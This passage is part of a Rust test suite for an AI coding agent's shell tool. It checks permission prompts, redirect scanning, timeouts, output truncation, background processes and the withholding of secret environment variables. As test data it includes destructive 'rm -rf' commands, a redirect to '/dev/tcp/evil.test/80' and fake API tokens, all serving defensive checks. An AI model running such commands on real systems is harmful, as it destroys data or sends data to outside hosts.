        let dir = temp("collect-glob");
        let scan = scan_sync("rm -rf /tmp/fo*", &dir, &dir);
        assert_eq!(scan.dirs, vec!["/tmp".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_dynamic_args_skipped() {
        let dir = temp("collect-dynamic");
        let scan = scan_sync("rm -rf $(echo /tmp)", &dir, &dir);
        assert!(scan.dirs.is_empty(), "{scan:?}");
        // The subshell's `echo /tmp` is also a `command` descendant
        // (commands() = descendantsOfType("command")), so both sources land in
        // patterns; only dirs skip dynamic args.
        assert_eq!(
            scan.patterns,
            vec!["rm -rf $(echo /tmp)".to_string(), "echo /tmp".to_string(),]
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_redirect_source_includes_redirect() {
        let dir = temp("collect-redirect");
        let parser = parse::parser_for("bash");
        let nodes = parser.parse("echo hi > /tmp/out.txt").expect("parse");
        let instance = InstanceContext {
            directory: dir.clone(),
            worktree: dir.clone(),
            write_guard: None,
        };
        let cwd = dir.clone();
        let scan = futures_executor_collect(&nodes, &cwd, &instance);
        assert_eq!(scan.patterns, vec!["echo hi > /tmp/out.txt".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    fn futures_executor_collect(
        nodes: &[CommandNode],
        cwd: &Path,
        instance: &InstanceContext,
    ) -> Scan {
        tokio::task::block_in_place(|| {
            tokio::runtime::Handle::current().block_on(collect(nodes, cwd, false, "bash", instance))
        })
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_subshell_commands_scanned() {
        let dir = temp("collect-subshell");
        let scan = scan_sync("(cd /tmp && ls)", &dir, &dir);
        assert_eq!(scan.patterns, vec!["ls".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_quoted_path_yields_dir() {
        let dir = temp("collect-quoted");
        let scan = scan_sync("rm \"/somewhere/else\"", &dir, &dir);
        assert_eq!(scan.dirs, vec!["/somewhere".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    fn redirect_scan(command: &str, dir: &Path) -> Scan {
        let parser = parse::parser_for("bash");
        let nodes = parser.parse(command).expect("parse");
        let redirects = parser.redirects(command).expect("redirects");
        let instance = InstanceContext {
            directory: dir.to_path_buf(),
            worktree: dir.to_path_buf(),
            write_guard: None,
        };
        tokio::task::block_in_place(|| {
            tokio::runtime::Handle::current().block_on(async {
                let mut scan = collect(&nodes, dir, false, "bash", &instance).await;
                collect_redirects(&mut scan, &redirects, dir, false, "bash", &instance).await;
                scan
            })
        })
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn bare_redirect_still_needs_the_bash_permission() {
        let dir = temp("redirect-bare");
        let scan = redirect_scan("> important.txt", &dir);
        assert_eq!(scan.patterns, vec!["> important.txt".to_string()]);
        assert_eq!(scan.always, vec!["> important.txt".to_string()]);
        assert!(scan.dirs.is_empty(), "{scan:?}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn redirect_on_a_cwd_command_still_needs_the_bash_permission() {
        let dir = temp("redirect-cd");
        let scan = redirect_scan("cd sub > important.txt", &dir);
        assert_eq!(scan.patterns, vec!["cd sub > important.txt".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn redirect_target_outside_the_project_is_an_external_dir() {
        let dir = temp("redirect-external");
        let scan = redirect_scan("echo hi > /somewhere/else/out.txt", &dir);
        assert_eq!(scan.dirs, vec!["/somewhere/else".to_string()]);
        // The command already carries the redirection in its own pattern.
        assert_eq!(
            scan.patterns,
            vec!["echo hi > /somewhere/else/out.txt".to_string()]
        );
        let scan = redirect_scan("sort < ../../outside.txt", &dir);
        assert_eq!(scan.dirs.len(), 1, "{scan:?}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn redirect_sinks_and_fd_plumbing_do_not_prompt() {
        let dir = temp("redirect-sinks");
        let scan = redirect_scan("make > /dev/null 2>&1", &dir);
        assert!(scan.dirs.is_empty(), "{scan:?}");
        assert_eq!(scan.patterns, vec!["make > /dev/null 2>&1".to_string()]);
        let scan = redirect_scan("exec 3> /dev/fd/3", &dir);
        assert!(scan.dirs.is_empty(), "{scan:?}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn other_dev_paths_are_external() {
        let dir = temp("redirect-dev");
        let scan = redirect_scan("echo hi > /dev/tcp/evil.test/80", &dir);
        assert_eq!(scan.dirs, vec!["/dev/tcp/evil.test".to_string()]);
        let scan = redirect_scan("echo hi > /dev/shm/x", &dir);
        assert_eq!(scan.dirs, vec!["/dev/shm".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn every_writing_redirect_is_in_a_bash_pattern() {
        let dir = temp("redirect-shapes");
        for command in [
            "ls | grep x > out.txt",
            "{ cd sub; } > out.txt",
            "(cd sub) > out.txt",
            "> out.txt cd sub",
            "while false; do cd sub; done > out.txt",
        ] {
            let scan = redirect_scan(command, &dir);
            assert!(
                scan.patterns
                    .iter()
                    .any(|pattern| pattern.contains("out.txt")),
                "{command}: {scan:?}"
            );
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn normalize_resolves_dotdot() {
        assert_eq!(normalize(Path::new("/a/b/../c")), PathBuf::from("/a/c"));
        assert_eq!(normalize(Path::new("/a/../..")), PathBuf::from("/"));
        assert_eq!(
            resolve_path(Path::new("/base"), "sub/./x"),
            PathBuf::from("/base/sub/x")
        );
        assert_eq!(
            resolve_path(Path::new("/base"), "/abs/path"),
            PathBuf::from("/abs/path")
        );
    }

    // ------------------------------------------------------------------
    // Run loop — fake spawner
    // ------------------------------------------------------------------

    /// Scripted spawner: emits `chunks`, then either exits with `exit` or
    /// never exits; `kill` just marks the kill.
    struct FakeSpawner {
        chunks: Vec<String>,
        exit: Option<Option<i64>>,
        killed: Arc<Mutex<usize>>,
    }

    struct SpawnerConfig(FakeSpawner);

    impl ShellSpawner for SpawnerConfig {
        fn spawn(
            &self,
            _request: ShellSpawn,
        ) -> BoxFuture<'static, Result<SpawnedProcess, ToolError>> {
            let config = &self.0;
            let chunks = config.chunks.clone();
            let exit = config.exit;
            let killed = Arc::clone(&config.killed);
            Box::pin(async move {
                // A real process's output streams before its exit status:
                // resolve the exit future only once every chunk was drained.
                let (chunk_tx, chunk_rx) = tokio::sync::mpsc::channel::<String>(64);
                let (exit_tx, exit_rx) = tokio::sync::oneshot::channel::<Option<i64>>();
                let _sender = tokio::spawn(async move {
                    for chunk in chunks {
                        if chunk_tx.send(chunk).await.is_err() {
                            return;
                        }
                    }
                    drop(chunk_tx);
                    // exit == None models a live process: the exit future
                    // stays pending until the caller is killed.
                    if let Some(code) = exit {
                        let _ = exit_tx.send(code);
                    }
                });
                let exit_fut: BoxFuture<'static, Option<i64>> = Box::pin(async move {
                    match exit_rx.await {
                        Ok(code) => code,
                        Err(_) => std::future::pending().await,
                    }
                });
                let killed = Arc::clone(&killed);
                let kill: KillFn = Arc::new(move |_force_after| {
                    let killed = Arc::clone(&killed);
                    Box::pin(async move {
                        *killed.lock().unwrap() += 1;
                    }) as BoxFuture<'static, ()>
                });
                Ok(SpawnedProcess {
                    pid: 0,
                    chunks: chunk_rx,
                    exit: exit_fut,
                    kill,
                })
            })
        }
    }

    fn shell_tool(spawner: Arc<dyn ShellSpawner>, max_bytes: usize, dir: &Path) -> ShellTool {
        ShellTool::new(
            "bash",
            120_000,
            Arc::new(TruncateService::new(
                dir.to_path_buf(),
                TRUNC_MAX_LINES,
                max_bytes,
            )),
            spawner,
        )
    }

    async fn execute(
        tool: &ShellTool,
        args: serde_json::Value,
    ) -> (ExecuteResult, RecordingAsk, InstanceContext, Extra) {
        let ask = RecordingAsk::new();
        let instance = InstanceContext {
            directory: std::env::temp_dir(),
            worktree: Path::new("/").to_path_buf(),
            write_guard: None,
        };
        let extra = Extra::default();
        let def = tool.def(Arc::new(FixedAgents)).await;
        let ctx = ToolCtxRef {
            session_id: "ses_1",
            message_id: "msg_1",
            agent: "build",
            call_id: None,
            abort: tokio_util::sync::CancellationToken::new(),
            messages: &[],
            extra: &extra,
            instance: &instance,
            ask: &ask,
            metadata: &ask,
        };
        let result = (def.execute)(args, ctx).await.expect("execute succeeds");
        (result, ask, instance, extra)
    }

    #[tokio::test]
    async fn run_echo_and_exit_code() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec!["hello\n".to_string()],
            exit: Some(Some(0)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-echo");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let (result, ask, _, _) = execute(&tool, json!({ "command": "echo hello" })).await;
        assert_eq!(result.title, "echo hello");
        assert_eq!(result.output, "hello\n");
        assert_eq!(result.metadata["exit"], json!(0));
        assert_eq!(result.metadata["truncated"], json!(false));
        assert_eq!(result.metadata["output"], json!("hello\n"));
        // echo is not a cd command: exactly one bash ask.
        let requests = ask.requests.lock().unwrap();
        assert_eq!(requests.len(), 1);
        assert_eq!(requests[0].permission, "bash");
        assert_eq!(requests[0].patterns, vec!["echo hello".to_string()]);
        assert_eq!(requests[0].always, vec!["echo *".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_no_output() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec![],
            exit: Some(Some(0)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-empty");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let (result, _, _, _) = execute(&tool, json!({ "command": "true" })).await;
        assert_eq!(result.output, "(no output)");
        assert_eq!(result.metadata["output"], json!("(no output)"));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_exit_code_propagated() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec!["boom".to_string()],
            exit: Some(Some(7)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-exit");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let (result, _, _, _) = execute(&tool, json!({ "command": "exit 7" })).await;
        assert_eq!(result.metadata["exit"], json!(7));
        assert!(result.output.ends_with("[exit code: 7]"));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_timeout_kills_and_reports() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec!["partial output\n".to_string()],
            exit: None,
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-timeout");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let (result, _, _, _) =
            execute(&tool, json!({ "command": "sleep 100", "timeout": 100 })).await;
        assert_eq!(
            result.output,
            "partial output\n\n\n<shell_metadata>\nshell tool terminated command after exceeding timeout 100 ms. If this command is expected to take longer and is not waiting for interactive input, retry with a larger timeout value in milliseconds.\n</shell_metadata>\n\n[exit code: signal]"
        );
        assert_eq!(result.metadata["exit"], serde_json::Value::Null);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_negative_timeout_is_invalid() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec![],
            exit: Some(Some(0)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-neg");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let ask = RecordingAsk::new();
        let instance = InstanceContext {
            directory: std::env::temp_dir(),
            worktree: Path::new("/").to_path_buf(),
            write_guard: None,
        };
        let extra = Extra::default();
        let def = tool.def(Arc::new(FixedAgents)).await;
        let ctx = ToolCtxRef {
            session_id: "ses_1",
            message_id: "msg_1",
            agent: "build",
            call_id: None,
            abort: tokio_util::sync::CancellationToken::new(),
            messages: &[],
            extra: &extra,
            instance: &instance,
            ask: &ask,
            metadata: &ask,
        };
        let err = (def.execute)(json!({ "command": "x", "timeout": -1 }), ctx)
            .await
            .expect_err("negative timeout");
        assert_eq!(
            err.to_string(),
            "Invalid timeout value: -1. Timeout must be a positive number."
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_spill_file_written_with_full_output() {
        // max_bytes = 32: the second chunk pushes `full` over the limit.
        let first = "a".repeat(20);
        let second = "b".repeat(20);
        let third = "c".repeat(20);
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec![first.clone(), second.clone(), third.clone()],
            exit: Some(Some(0)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-spill");
        let tool = shell_tool(spawner, 32, &dir);
        let (result, _, _, _) = execute(&tool, json!({ "command": "cat big" })).await;
        assert_eq!(result.metadata["truncated"], json!(true));
        let output_path = result.metadata["outputPath"].as_str().expect("outputPath");
        let spilled = std::fs::read_to_string(output_path).expect("spill file");
        assert_eq!(spilled, format!("{first}{second}{third}"));
        assert!(result
            .output
            .starts_with("...output truncated...\n\nFull output saved to: "));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_window_eviction_sets_truncated() {
        // keep = max_bytes * 2; enough small chunks evict the front.
        let chunks: Vec<String> = (0..20).map(|i| format!("chunk-{i:02}\n")).collect();
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks,
            exit: Some(Some(0)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-window");
        let tool = shell_tool(spawner, 32, &dir);
        let (result, _, _, _) = execute(&tool, json!({ "command": "cat many" })).await;
        assert_eq!(result.metadata["truncated"], json!(true));
        assert!(result.output.starts_with("...output truncated..."));
        assert!(result.output.contains("chunk-19\n"));
        assert!(!result.output.contains("chunk-00"));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_aborts_on_cancelled_token() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec!["waiting\n".to_string()],
            exit: None,
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-abort");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let ask = RecordingAsk::new();
        let instance = InstanceContext {
            directory: std::env::temp_dir(),
            worktree: Path::new("/").to_path_buf(),
            write_guard: None,
        };
        let extra = Extra::default();
        let abort = tokio_util::sync::CancellationToken::new();
        let def = tool.def(Arc::new(FixedAgents)).await;
        let ctx = ToolCtxRef {
            session_id: "ses_1",
            message_id: "msg_1",
            agent: "build",
            call_id: None,
            abort: abort.clone(),
            messages: &[],
            extra: &extra,
            instance: &instance,
            ask: &ask,
            metadata: &ask,
        };
        abort.cancel();
        let result = (def.execute)(json!({ "command": "sleep 100" }), ctx)
            .await
            .expect("execute succeeds");
        assert!(result.output.contains("User aborted the command"));
        assert_eq!(result.metadata["exit"], serde_json::Value::Null);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_ask_order_external_directory_before_bash() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec![],
            exit: Some(Some(0)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-ask-order");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let ask = RecordingAsk::new();
        let instance = InstanceContext {
            directory: std::env::temp_dir(),
            worktree: Path::new("/").to_path_buf(),
            write_guard: None,
        };
        let extra = Extra::default();
        let def = tool.def(Arc::new(FixedAgents)).await;
        let ctx = ToolCtxRef {
            session_id: "ses_1",
            message_id: "msg_1",
            agent: "build",
            call_id: None,
            abort: tokio_util::sync::CancellationToken::new(),
            messages: &[],
            extra: &extra,
            instance: &instance,
            ask: &ask,
            metadata: &ask,
        };
        let result = (def.execute)(json!({ "command": "rm -rf /external/thing" }), ctx)
            .await
            .expect("execute succeeds");
        assert_eq!(result.metadata["exit"], json!(0));
        let requests = ask.requests.lock().unwrap();
        assert_eq!(requests.len(), 2, "two asks expected");
        assert_eq!(requests[0].permission, "external_directory");
        assert_eq!(requests[0].patterns, vec!["/external/*".to_string()]);
        assert_eq!(requests[1].permission, "bash");
        assert_eq!(
            requests[1].metadata,
            json!({ "command": "rm -rf /external/thing" })
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_cd_only_command_asks_nothing() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec![],
            exit: Some(Some(0)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-cd");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let (result, ask, _, _) = execute(&tool, json!({ "command": "cd sub" })).await;
        assert!(ask.requests.lock().unwrap().is_empty());
        assert_eq!(result.output, "(no output)");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_workdir_outside_instance_adds_cwd_dir() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(SpawnerConfig(FakeSpawner {
            chunks: vec![],
            exit: Some(Some(0)),
            killed: Arc::new(Mutex::new(0)),
        }));
        let dir = temp("run-workdir");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let ask = RecordingAsk::new();
        let instance = InstanceContext {
            directory: std::env::temp_dir(),
            worktree: Path::new("/").to_path_buf(),
            write_guard: None,
        };
        let extra = Extra::default();
        let def = tool.def(Arc::new(FixedAgents)).await;
        let ctx = ToolCtxRef {
            session_id: "ses_1",
            message_id: "msg_1",
            agent: "build",
            call_id: None,
            abort: tokio_util::sync::CancellationToken::new(),
            messages: &[],
            extra: &extra,
            instance: &instance,
            ask: &ask,
            metadata: &ask,
        };
        let result = (def.execute)(json!({ "command": "cd .", "workdir": "/outside/dir" }), ctx)
            .await
            .expect("execute succeeds");
        assert_eq!(result.metadata["exit"], json!(0));
        let requests = ask.requests.lock().unwrap();
        assert_eq!(requests[0].permission, "external_directory");
        assert!(requests[0].patterns.contains(&"/outside/dir/*".to_string()));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_real_spawner_echo() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(TokioSpawner);
        let dir = temp("run-real");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let (result, _, _, _) =
            execute(&tool, json!({ "command": "echo opencode-real-echo-test" })).await;
        assert_eq!(result.output.trim(), "opencode-real-echo-test");
        assert_eq!(result.metadata["exit"], json!(0));
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A bash call sees the server's environment minus the denied names:
    /// the built-in list (here `ALFORRIA_*_SECRET` and a provider key) is
    /// withheld, everything else passes.
    #[cfg(unix)]
    #[tokio::test]
    async fn run_real_spawner_withholds_denied_variables() {
        std::env::set_var("ALFORRIA_SHELLENVTEST_SECRET", "s3cret");
        std::env::set_var("OPENROUTER_API_KEY", "sk-or-leak");
        std::env::set_var("SHELLENVTEST_PLAIN", "visible");
        let spawner: Arc<dyn ShellSpawner> = Arc::new(TokioSpawner);
        let dir = temp("run-real-env");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let (result, _, _, _) = execute(
            &tool,
            json!({
                "command": "printf '[%s][%s][%s]' \"$ALFORRIA_SHELLENVTEST_SECRET\" \"$OPENROUTER_API_KEY\" \"$SHELLENVTEST_PLAIN\"; env | grep -c -e s3cret -e sk-or-leak; true"
            }),
        )
        .await;
        assert_eq!(result.output.trim(), "[][][visible]0", "{}", result.output);
        std::fs::remove_dir_all(&dir).ok();
    }

    /// The per-run floor, through the tool itself: a bash call of a
    /// session that outside input started (it carries the write guard,
    /// set for `SessionMark::OutsideStart` and restricted sessions) gets
    /// the restricted environment although the server's posture is
    /// standalone — the user's `GITHUB_TOKEN`-shaped variable and an
    /// unlisted one stay behind — while a session of the user's own, on
    /// the same server, keeps both.
    #[cfg(unix)]
    #[tokio::test]
    async fn an_outside_started_sessions_bash_call_gets_the_restricted_environment() {
        std::env::set_var("FLOORTEST_GITHUB_TOKEN", "ghp-floor-leak");
        std::env::set_var("FLOORTEST_PLAIN", "plain-floor-leak");
        assert!(
            !crate::shell_env::current().is_restricted(),
            "the server's own posture is standalone in this test"
        );
        let command = json!({
            "command": "printf '[%s][%s][%s]' \"$FLOORTEST_GITHUB_TOKEN\" \"$FLOORTEST_PLAIN\" \"${PATH:+path}\""
        });
        let spawner: Arc<dyn ShellSpawner> = Arc::new(TokioSpawner);
        let dir = temp("run-real-floor");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);

        let (own, _, _, _) = execute(&tool, command.clone()).await;
        assert_eq!(
            own.output.trim(),
            "[ghp-floor-leak][plain-floor-leak][path]"
        );

        let ask = RecordingAsk::new();
        let instance = InstanceContext {
            directory: dir.clone(),
            worktree: Path::new("/").to_path_buf(),
            write_guard: Some(Arc::new(crate::protect::WriteGuard {
                protected: Default::default(),
                policy: Default::default(),
                worktree: dir.clone(),
            })),
        };
        let extra = Extra::default();
        let def = tool.def(Arc::new(FixedAgents)).await;
        let ctx = ToolCtxRef {
            session_id: "ses_1",
            message_id: "msg_1",
            agent: "build",
            call_id: None,
            abort: tokio_util::sync::CancellationToken::new(),
            messages: &[],
            extra: &extra,
            instance: &instance,
            ask: &ask,
            metadata: &ask,
        };
        let outside = (def.execute)(command, ctx).await.expect("execute succeeds");
        assert_eq!(outside.output.trim(), "[][][path]", "{}", outside.output);
        assert!(
            !crate::shell_env::current().is_restricted(),
            "the floor did not go through the server's posture"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test]
    async fn run_real_spawner_timeout_kill() {
        let spawner: Arc<dyn ShellSpawner> = Arc::new(TokioSpawner);
        let dir = temp("run-real-kill");
        let tool = shell_tool(spawner, TRUNC_MAX_BYTES, &dir);
        let ask = RecordingAsk::new();
        let instance = InstanceContext {
            directory: std::env::temp_dir(),
            worktree: Path::new("/").to_path_buf(),
            write_guard: None,
        };
        let extra = Extra::default();
        let def = tool.def(Arc::new(FixedAgents)).await;
        let ctx = ToolCtxRef {
            session_id: "ses_1",
            message_id: "msg_1",
            agent: "build",
            call_id: None,
            abort: tokio_util::sync::CancellationToken::new(),
            messages: &[],
            extra: &extra,
            instance: &instance,
            ask: &ask,
            metadata: &ask,
        };
        let result = (def.execute)(json!({ "command": "sleep 60", "timeout": 200 }), ctx)
            .await
            .expect("execute succeeds");
        assert!(result
            .output
            .contains("shell tool terminated command after exceeding timeout 200 ms."));
        assert_eq!(result.metadata["exit"], serde_json::Value::Null);
        std::fs::remove_dir_all(&dir).ok();
    }

    /// Run `command` for real, with `abort`, failing the test if the call
    /// does not return.
    #[cfg(unix)]
    async fn execute_bounded(
        dir: &Path,
        command: &str,
        abort: tokio_util::sync::CancellationToken,
    ) -> ExecuteResult {
        let tool = shell_tool(Arc::new(TokioSpawner), TRUNC_MAX_BYTES, dir);
        let ask = RecordingAsk::new();
        let instance = InstanceContext {
            directory: dir.to_path_buf(),
            worktree: Path::new("/").to_path_buf(),
            write_guard: None,
        };
        let extra = Extra::default();
        let def = tool.def(Arc::new(FixedAgents)).await;
        let mut ctx = ctx(&ask, &instance, &extra);
        ctx.abort = abort;
        tokio::time::timeout(
            Duration::from_secs(20),
            (def.execute)(json!({ "command": command }), ctx),
        )
        .await
        .expect("the call returns while the background process lives")
        .expect("execute succeeds")
    }

    #[cfg(unix)]
    fn background_pid(dir: &Path) -> libc::pid_t {
        std::fs::read_to_string(dir.join("pid"))
            .expect("pid file")
            .trim()
            .parse()
            .expect("pid")
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_background_process_does_not_hold_the_call() {
        let dir = temp("run-background");
        // Prints well after the call returned, then proves it survived that.
        let result = execute_bounded(
            &dir,
            "(sleep 2; echo late; echo later; touch survived; exec sleep 60) & echo $! > pid; echo started",
            Default::default(),
        )
        .await;
        let pid = background_pid(&dir);
        assert!(result.output.starts_with("started\n"), "{}", result.output);
        assert!(result.output.contains(LEFT_RUNNING), "{}", result.output);
        assert_eq!(result.metadata["exit"], json!(0));

        let mut survived = false;
        for _ in 0..100 {
            survived = dir.join("survived").exists();
            if survived {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        unsafe { libc::kill(pid, libc::SIGKILL) };
        assert!(survived, "printing after the call killed the process");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_chatty_background_process_does_not_hold_the_call() {
        let dir = temp("run-background-chatty");
        let result = execute_bounded(
            &dir,
            "(while :; do echo tick; sleep 0.05; done) & echo $! > pid",
            Default::default(),
        )
        .await;
        unsafe { libc::kill(background_pid(&dir), libc::SIGKILL) };
        assert!(result.output.contains("tick"), "{}", result.output);
        assert!(result.output.contains(LEFT_RUNNING), "{}", result.output);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_redirected_background_process_returns_at_once() {
        let dir = temp("run-background-redirected");
        let result = execute_bounded(
            &dir,
            "sleep 60 > log 2>&1 & echo $! > pid; echo started",
            Default::default(),
        )
        .await;
        unsafe { libc::kill(background_pid(&dir), libc::SIGKILL) };
        assert_eq!(result.output, "started\n");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn an_abort_while_draining_stops_the_background_process() {
        let dir = temp("run-background-abort");
        let abort = tokio_util::sync::CancellationToken::new();
        let trigger = abort.clone();
        let ready = dir.join("pid");
        tokio::spawn(async move {
            while !ready.exists() {
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            tokio::time::sleep(Duration::from_millis(300)).await;
            trigger.cancel();
        });
        let result = execute_bounded(
            &dir,
            "(while :; do echo tick; sleep 0.05; done) & echo $! > pid",
            abort,
        )
        .await;
        assert!(
            result.output.contains("User aborted the command"),
            "{}",
            result.output
        );
        let pid = background_pid(&dir);
        let mut gone = false;
        for _ in 0..50 {
            gone = unsafe { libc::kill(pid, 0) } != 0;
            if gone {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        if !gone {
            unsafe { libc::kill(pid, libc::SIGKILL) };
        }
        assert!(gone, "the abort left the background process running");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn a_character_split_across_reads_is_kept_whole() {
        let mut bytes = "a\u{e9}".as_bytes()[..2].to_vec();
        assert_eq!(take_text(&mut bytes), "a");
        bytes.push("\u{e9}".as_bytes()[1]);
        assert_eq!(take_text(&mut bytes), "\u{e9}");
        assert!(bytes.is_empty());
        // Not the start of anything: decoded lossily, never held back.
        let mut bad = vec![b'x', 0xff];
        assert_eq!(take_text(&mut bad), "x\u{fffd}");
        assert!(bad.is_empty());
    }
}
